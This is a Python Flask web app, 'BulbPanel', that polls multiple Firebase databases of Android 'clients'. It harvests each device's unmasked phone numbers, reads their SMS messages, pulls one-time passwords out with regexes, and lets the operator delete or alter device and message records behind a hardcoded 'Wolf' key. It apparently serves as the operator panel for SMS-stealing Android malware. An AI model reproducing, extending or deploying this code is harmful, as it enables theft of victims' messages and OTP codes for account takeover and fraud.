# language: python3 | BulbPanel v2 | Flask
"""BulbPanel — full-access multi-Firebase device admin (no number masking).

Auth key: Wolf (env BULB_AUTH_KEY)
Poll: 5s. CRUD devices + messages when Firebase rules allow write.
"""
from __future__ import annotations

import json
import os
import re
import threading
import time
from concurrent.futures import ThreadPoolExecutor, as_completed
from datetime import datetime, timezone
from functools import wraps
from pathlib import Path
from typing import Any

import requests
from flask import Flask, jsonify, redirect, render_template, request, session, url_for

APP_DIR = Path(__file__).resolve().parent
DATA_DIR = Path(os.environ.get("DATA_DIR") or (APP_DIR / "data"))
DATA_DIR.mkdir(parents=True, exist_ok=True)
CFG_PATH = DATA_DIR / "config.json"

AUTH_KEY = os.environ.get("BULB_AUTH_KEY", "Wolf")
POLL_SECONDS = int(os.environ.get("BULB_POLL_SECONDS", "5"))

app = Flask(__name__)
app.secret_key = os.environ.get("SECRET_KEY", "bulb-panel-wolf-2026-v2")

_lock = threading.Lock()
_cache: dict[str, Any] = {
    "devices": [],
    "messages": [],
    "updated_at": 0,
    "errors": [],
    "fb_status": [],
}

PHONE_RE = re.compile(r"(?:\+?91[\s\-]?)?([6-9]\d{9})")


def load_cfg() -> dict:
    if CFG_PATH.exists():
        try:
            return json.loads(CFG_PATH.read_text(encoding="utf-8"))
        except Exception:
            pass
    return {"firebases": []}


def save_cfg(cfg: dict) -> None:
    CFG_PATH.write_text(json.dumps(cfg, indent=2), encoding="utf-8")


def parse_fb_entry(raw: str) -> tuple[str, str | None]:
    raw = (raw or "").strip()
    if "|||" in raw:
        url, secret = raw.split("|||", 1)
        return url.strip().rstrip("/"), secret.strip() or None
    return raw.rstrip("/"), None


def fb_url(base: str, path: str, secret: str | None, params: dict | None = None) -> tuple[str, dict]:
    url = f"{base.rstrip('/')}/{path.lstrip('/')}.json"
    q: dict = {}
    if secret:
        q["auth"] = secret
    if params:
        q.update(params)
    return url, q


def fb_get(base: str, path: str, secret: str | None = None, params: dict | None = None) -> Any:
    url, q = fb_url(base, path, secret, params)
    r = requests.get(url, params=q, timeout=20)
    if r.status_code in (401, 403):
        raise PermissionError(f"PERMISSION_DENIED {path}")
    if r.status_code == 404:
        return None
    r.raise_for_status()
    return r.json()


def fb_put(base: str, path: str, data: Any, secret: str | None = None) -> Any:
    url, q = fb_url(base, path, secret)
    r = requests.put(url, params=q, json=data, timeout=20)
    if r.status_code in (401, 403):
        raise PermissionError(f"PERMISSION_DENIED write {path}")
    r.raise_for_status()
    return r.json() if r.content else None


def fb_patch(base: str, path: str, data: dict, secret: str | None = None) -> Any:
    url, q = fb_url(base, path, secret)
    r = requests.patch(url, params=q, json=data, timeout=20)
    if r.status_code in (401, 403):
        raise PermissionError(f"PERMISSION_DENIED patch {path}")
    r.raise_for_status()
    return r.json() if r.content else None


def fb_delete(base: str, path: str, secret: str | None = None) -> None:
    url, q = fb_url(base, path, secret)
    r = requests.delete(url, params=q, timeout=20)
    if r.status_code in (401, 403):
        raise PermissionError(f"PERMISSION_DENIED delete {path}")
    if r.status_code not in (200, 204):
        r.raise_for_status()


def is_online(dev: dict) -> bool:
    for key in ("status", "isOnline", "online", "is_online"):
        v = dev.get(key)
        if v is True or v == 1:
            return True
        if isinstance(v, str) and v.strip().lower() in ("true", "online", "1", "yes"):
            return True
    return False


def dig_phones(obj: Any, out: list, depth: int = 0) -> None:
    if depth > 4 or obj is None:
        return
    if isinstance(obj, str):
        for m in PHONE_RE.finditer(obj):
            p = m.group(1)
            if p not in out:
                out.append(p)
    elif isinstance(obj, dict):
        for k, v in obj.items():
            kl = str(k).lower()
            if any(x in kl for x in ("phone", "mob", "number", "msisdn", "sim")):
                dig_phones(v, out, depth + 1)
            elif isinstance(v, (dict, list, str)):
                dig_phones(v, out, depth + 1)
    elif isinstance(obj, list):
        for x in obj[:30]:
            dig_phones(x, out, depth + 1)


def extract_numbers(dev: dict) -> list[str]:
    """Every phone found — never hide / mask."""
    found: list[str] = []
    for key in ("mobNo", "phoneNumber", "phone", "number", "mobile", "msisdn"):
        dig_phones(dev.get(key), found)
    dig_phones(dev.get("sims"), found)
    dig_phones(dev.get("messages"), found)
    dig_phones(dev.get("commands"), found)
    dig_phones(dev.get("command"), found)
    if not found:
        dig_phones(dev, found)
    return found


def fmt_phone(p: str) -> str:
    d = re.sub(r"\D", "", p)
    if len(d) == 12 and d.startswith("91"):
        d = d[2:]
    if len(d) == 10:
        return "+91 " + d
    return p


def device_label(dev: dict, did: str) -> str:
    for k in (
        "deviceName",
        "modelName",
        "model",
        "name",
        "label",
        "customName",
        "friendlyName",
        "displayName",
        "deviceModel",
    ):
        v = dev.get(k)
        if v and str(v).strip() and not str(v).startswith("@"):
            return str(v).strip()[:40]
    return did[:16]


def msg_body(msg: dict) -> str:
    if not isinstance(msg, dict):
        return str(msg or "")
    for k in ("message", "body", "text", "sms", "content", "msg"):
        v = msg.get(k)
        if v is not None and str(v).strip():
            return str(v)
    return ""


def msg_sender(msg: dict) -> str:
    if not isinstance(msg, dict):
        return ""
    for k in ("sender", "from", "address", "src"):
        v = msg.get(k)
        if v is not None and str(v).strip():
            return str(v)
    return ""


def msg_time(msg: dict) -> str:
    if not isinstance(msg, dict):
        return ""
    for k in ("time", "timestamp", "date", "dateTime", "receivedAt", "ts"):
        v = msg.get(k)
        if v is None:
            continue
        if isinstance(v, (int, float)):
            try:
                ts = v / 1000 if v > 1e12 else v
                return datetime.fromtimestamp(ts, tz=timezone.utc).astimezone().strftime("%Y-%m-%d %H:%M:%S")
            except Exception:
                return str(v)
        return str(v)[:19]
    return ""


def extract_otp(text: str) -> str | None:
    if not text:
        return None
    m = re.search(r"(?i)\bOTP\b\s*(?:is|:|-)?\s*(\d{4,8})\b", text)
    if m:
        return m.group(1)
    m = re.search(r"(?i)(?:code|password)\s*(?:is|:)?\s*(\d{4,8})\b", text)
    if m:
        return m.group(1)
    m = re.search(r"(?<!\d)(\d{4,8})(?!\d)", text)
    return m.group(1) if m else None


def fetch_one_device(base: str, secret: str | None, did: str) -> dict | None:
    try:
        dev = fb_get(base, f"clients/{did}", secret)
    except Exception:
        return None
    if not isinstance(dev, dict):
        return None
    nums = extract_numbers(dev)
    return {
        "id": did,
        "android_id": did,
        "fb": base,
        "name": device_label(dev, did),
        "online": is_online(dev),
        "locked": bool(dev.get("locked") or dev.get("isLocked") or dev.get("is_locked")),
        "numbers": [fmt_phone(n) for n in nums],
        "numbers_raw": nums,
        "battery": dev.get("battery"),
        "model": device_label(dev, did),
        "raw_keys": sorted(dev.keys())[:40],
    }


def fetch_device_msgs(base: str, secret: str | None, did: str, limit: int = 20) -> list[dict]:
    try:
        msgs = fb_get(
            base,
            f"messages/{did}",
            secret,
            {"orderBy": '"$key"', "limitToLast": str(limit)},
        )
    except Exception:
        return []
    rows = []
    if not isinstance(msgs, dict):
        return rows
    for mk, mv in msgs.items():
        if not isinstance(mv, dict):
            continue
        body = msg_body(mv)
        if not body:
            continue
        rows.append(
            {
                "key": mk,
                "device_id": did,
                "sender": msg_sender(mv) or "SMS",
                "body": body,
                "time": msg_time(mv),
                "otp": extract_otp(body),
                "fb": base,
            }
        )
    rows.sort(key=lambda x: x.get("key") or "", reverse=True)
    return rows


def resolve_entries(cfg: dict) -> list[tuple[str, str | None, str]]:
    out = []
    for entry in cfg.get("firebases") or []:
        if isinstance(entry, str):
            base, secret = parse_fb_entry(entry)
            label = base
        elif isinstance(entry, dict):
            base, secret = parse_fb_entry(entry.get("url") or "")
            secret = entry.get("secret") or secret
            label = entry.get("label") or base
        else:
            continue
        if base.startswith("http"):
            out.append((base, secret, label))
    return out


def refresh_cache() -> None:
    cfg = load_cfg()
    devices: list[dict] = []
    feed: list[dict] = []
    errors: list[str] = []
    fb_status: list[dict] = []

    for base, secret, label in resolve_entries(cfg):
        st = {"url": base, "label": label, "ok": False, "devices": 0, "error": None}
        try:
            shallow = fb_get(base, "clients", secret, {"shallow": "true"})
            if not isinstance(shallow, dict):
                st["error"] = "empty clients"
                fb_status.append(st)
                continue
            ids = list(shallow.keys())
            st["devices"] = len(ids)
            st["ok"] = True
            # parallel fetch devices (cap 120 for speed)
            sample = ids[:120]
            with ThreadPoolExecutor(max_workers=16) as pool:
                futs = {pool.submit(fetch_one_device, base, secret, did): did for did in sample}
                for fut in as_completed(futs):
                    row = fut.result()
                    if row:
                        devices.append(row)
            # messages for online or first 40 devices
            msg_ids = [d["id"] for d in devices if d.get("online")][:40]
            if not msg_ids:
                msg_ids = [d["id"] for d in devices[:30]]
            with ThreadPoolExecutor(max_workers=12) as pool:
                futs = {pool.submit(fetch_device_msgs, base, secret, did, 12): did for did in msg_ids}
                for fut in as_completed(futs):
                    for m in fut.result():
                        # attach number from device row
                        dev = next((x for x in devices if x["id"] == m["device_id"]), None)
                        m["number"] = (dev["numbers"][0] if dev and dev["numbers"] else "—")
                        m["device_name"] = dev["name"] if dev else m["device_id"][:12]
                        feed.append(m)
        except PermissionError as e:
            st["error"] = str(e)
            errors.append(str(e))
        except Exception as e:
            st["error"] = f"{type(e).__name__}: {e}"
            errors.append(f"{label}: {st['error']}")
        fb_status.append(st)

    feed.sort(key=lambda x: x.get("key") or "", reverse=True)
    devices.sort(key=lambda d: (not d["online"], d["id"]))

    with _lock:
        _cache["devices"] = devices
        _cache["messages"] = feed[:300]
        _cache["updated_at"] = time.time()
        _cache["errors"] = errors[-30:]
        _cache["fb_status"] = fb_status


def bg_poller() -> None:
    while True:
        try:
            refresh_cache()
        except Exception:
            pass
        time.sleep(POLL_SECONDS)


def login_required(fn):
    @wraps(fn)
    def wrap(*a, **k):
        if session.get("auth") is True:
            return fn(*a, **k)
        if request.path.startswith("/api/"):
            return jsonify({"ok": False, "error": "unauthorized"}), 401
        return redirect(url_for("login"))

    return wrap


def find_secret(fb: str) -> str | None:
    fb = fb.rstrip("/")
    for base, secret, _ in resolve_entries(load_cfg()):
        if base.rstrip("/") == fb:
            return secret
    return None


@app.route("/login", methods=["GET", "POST"])
def login():
    err = ""
    if request.method == "POST":
        if (request.form.get("key") or "").strip() == AUTH_KEY:
            session["auth"] = True
            return redirect(url_for("index"))
        err = "Invalid access key"
    return render_template("login.html", error=err)


@app.route("/logout")
def logout():
    session.clear()
    return redirect(url_for("login"))


@app.route("/")
@login_required
def index():
    return render_template("index.html")


@app.route("/api/state")
@login_required
def api_state():
    with _lock:
        return jsonify(
            {
                "ok": True,
                "devices": _cache["devices"],
                "messages": _cache["messages"],
                "errors": _cache["errors"],
                "fb_status": _cache["fb_status"],
                "updated_at": _cache["updated_at"],
                "online_count": sum(1 for d in _cache["devices"] if d.get("online")),
                "total": len(_cache["devices"]),
            }
        )


@app.route("/api/device/<path:device_id>/messages")
@login_required
def api_device_messages(device_id: str):
    fb = (request.args.get("fb") or "").rstrip("/")
    if not fb:
        return jsonify({"ok": False, "error": "fb required"}), 400
    secret = find_secret(fb)
    try:
        rows = fetch_device_msgs(fb, secret, device_id, 100)
        # enrich numbers from client
        try:
            dev = fb_get(fb, f"clients/{device_id}", secret) or {}
            nums = extract_numbers(dev) if isinstance(dev, dict) else []
        except Exception:
            nums = []
        for m in rows:
            m["number"] = fmt_phone(nums[0]) if nums else "—"
        return jsonify({"ok": True, "messages": rows, "numbers": [fmt_phone(n) for n in nums], "android_id": device_id})
    except PermissionError as e:
        return jsonify({"ok": False, "error": str(e)}), 403
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)}), 500


@app.route("/api/device/<path:device_id>", methods=["DELETE", "PATCH"])
@login_required
def api_device_mutate(device_id: str):
    fb = (request.args.get("fb") or request.json.get("fb") if request.is_json else None) or ""
    fb = str(fb).rstrip("/")
    if not fb:
        return jsonify({"ok": False, "error": "fb required"}), 400
    secret = find_secret(fb)
    try:
        if request.method == "DELETE":
            fb_delete(fb, f"clients/{device_id}", secret)
            try:
                fb_delete(fb, f"messages/{device_id}", secret)
            except Exception:
                pass
            return jsonify({"ok": True, "deleted": device_id})
        data = request.get_json(force=True, silent=True) or {}
        patch = data.get("patch") or {}
        if not isinstance(patch, dict) or not patch:
            return jsonify({"ok": False, "error": "patch object required"}), 400
        fb_patch(fb, f"clients/{device_id}", patch, secret)
        return jsonify({"ok": True})
    except PermissionError as e:
        return jsonify({"ok": False, "error": str(e)}), 403
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)}), 500


@app.route("/api/message", methods=["DELETE"])
@login_required
def api_message_delete():
    data = request.get_json(force=True, silent=True) or {}
    fb = (data.get("fb") or "").rstrip("/")
    did = data.get("device_id") or ""
    key = data.get("key") or ""
    if not (fb and did and key):
        return jsonify({"ok": False, "error": "fb, device_id, key required"}), 400
    secret = find_secret(fb)
    try:
        fb_delete(fb, f"messages/{did}/{key}", secret)
        return jsonify({"ok": True})
    except PermissionError as e:
        return jsonify({"ok": False, "error": str(e)}), 403
    except Exception as e:
        return jsonify({"ok": False, "error": str(e)}), 500


@app.route("/api/firebases", methods=["GET", "POST", "DELETE"])
@login_required
def api_firebases():
    cfg = load_cfg()
    if request.method == "GET":
        out = []
        for e in cfg.get("firebases") or []:
            if isinstance(e, str):
                base, sec = parse_fb_entry(e)
                out.append({"url": base, "has_secret": bool(sec)})
            else:
                out.append(
                    {
                        "url": (e or {}).get("url"),
                        "label": (e or {}).get("label"),
                        "has_secret": bool((e or {}).get("secret")),
                    }
                )
        return jsonify({"ok": True, "firebases": out})
    if request.method == "DELETE":
        data = request.get_json(force=True, silent=True) or {}
        url = (data.get("url") or "").rstrip("/")
        cfg["firebases"] = [
            e
            for e in (cfg.get("firebases") or [])
            if parse_fb_entry(e if isinstance(e, str) else (e or {}).get("url", ""))[0] != url
        ]
        save_cfg(cfg)
        threading.Thread(target=refresh_cache, daemon=True).start()
        return jsonify({"ok": True})
    data = request.get_json(force=True, silent=True) or {}
    url = (data.get("url") or "").strip()
    secret = (data.get("secret") or "").strip() or None
    label = (data.get("label") or "").strip() or None
    if not url.startswith("http"):
        return jsonify({"ok": False, "error": "url must start with http"}), 400
    entry = {"url": url.rstrip("/"), "secret": secret, "label": label}
    base = url.rstrip("/")
    new_lst = []
    replaced = False
    for e in cfg.get("firebases") or []:
        cur = parse_fb_entry(e if isinstance(e, str) else (e or {}).get("url", ""))[0]
        if cur == base:
            new_lst.append(entry)
            replaced = True
        else:
            new_lst.append(e)
    if not replaced:
        new_lst.append(entry)
    cfg["firebases"] = new_lst
    save_cfg(cfg)
    threading.Thread(target=refresh_cache, daemon=True).start()
    return jsonify({"ok": True})


@app.route("/api/fb_check", methods=["POST"])
@login_required
def api_fb_check():
    data = request.get_json(force=True, silent=True) or {}
    url = (data.get("url") or "").strip().rstrip("/")
    secret = (data.get("secret") or "").strip() or None
    if "|||" in url:
        url, secret = parse_fb_entry(url)
    if not url.startswith("http"):
        return jsonify({"ok": False, "error": "bad url"}), 400
    try:
        shallow = fb_get(url, "clients", secret, {"shallow": "true"})
        n = len(shallow) if isinstance(shallow, dict) else 0
        # sample one number
        sample_num = None
        sample_id = None
        if isinstance(shallow, dict) and shallow:
            sample_id = list(shallow.keys())[0]
            dev = fb_get(url, f"clients/{sample_id}", secret) or {}
            nums = extract_numbers(dev) if isinstance(dev, dict) else []
            sample_num = fmt_phone(nums[0]) if nums else None
        return jsonify(
            {
                "ok": True,
                "devices": n,
                "sample_android_id": sample_id,
                "sample_number": sample_num,
                "readable": True,
            }
        )
    except Exception as e:
        return jsonify({"ok": False, "error": str(e), "readable": False})


@app.route("/api/refresh", methods=["POST"])
@login_required
def api_refresh():
    refresh_cache()
    return jsonify({"ok": True, "updated_at": _cache["updated_at"]})


threading.Thread(target=bg_poller, daemon=True).start()

if __name__ == "__main__":
    port = int(os.environ.get("PORT", "8080"))
    app.run(host="0.0.0.0", port=port, debug=False)
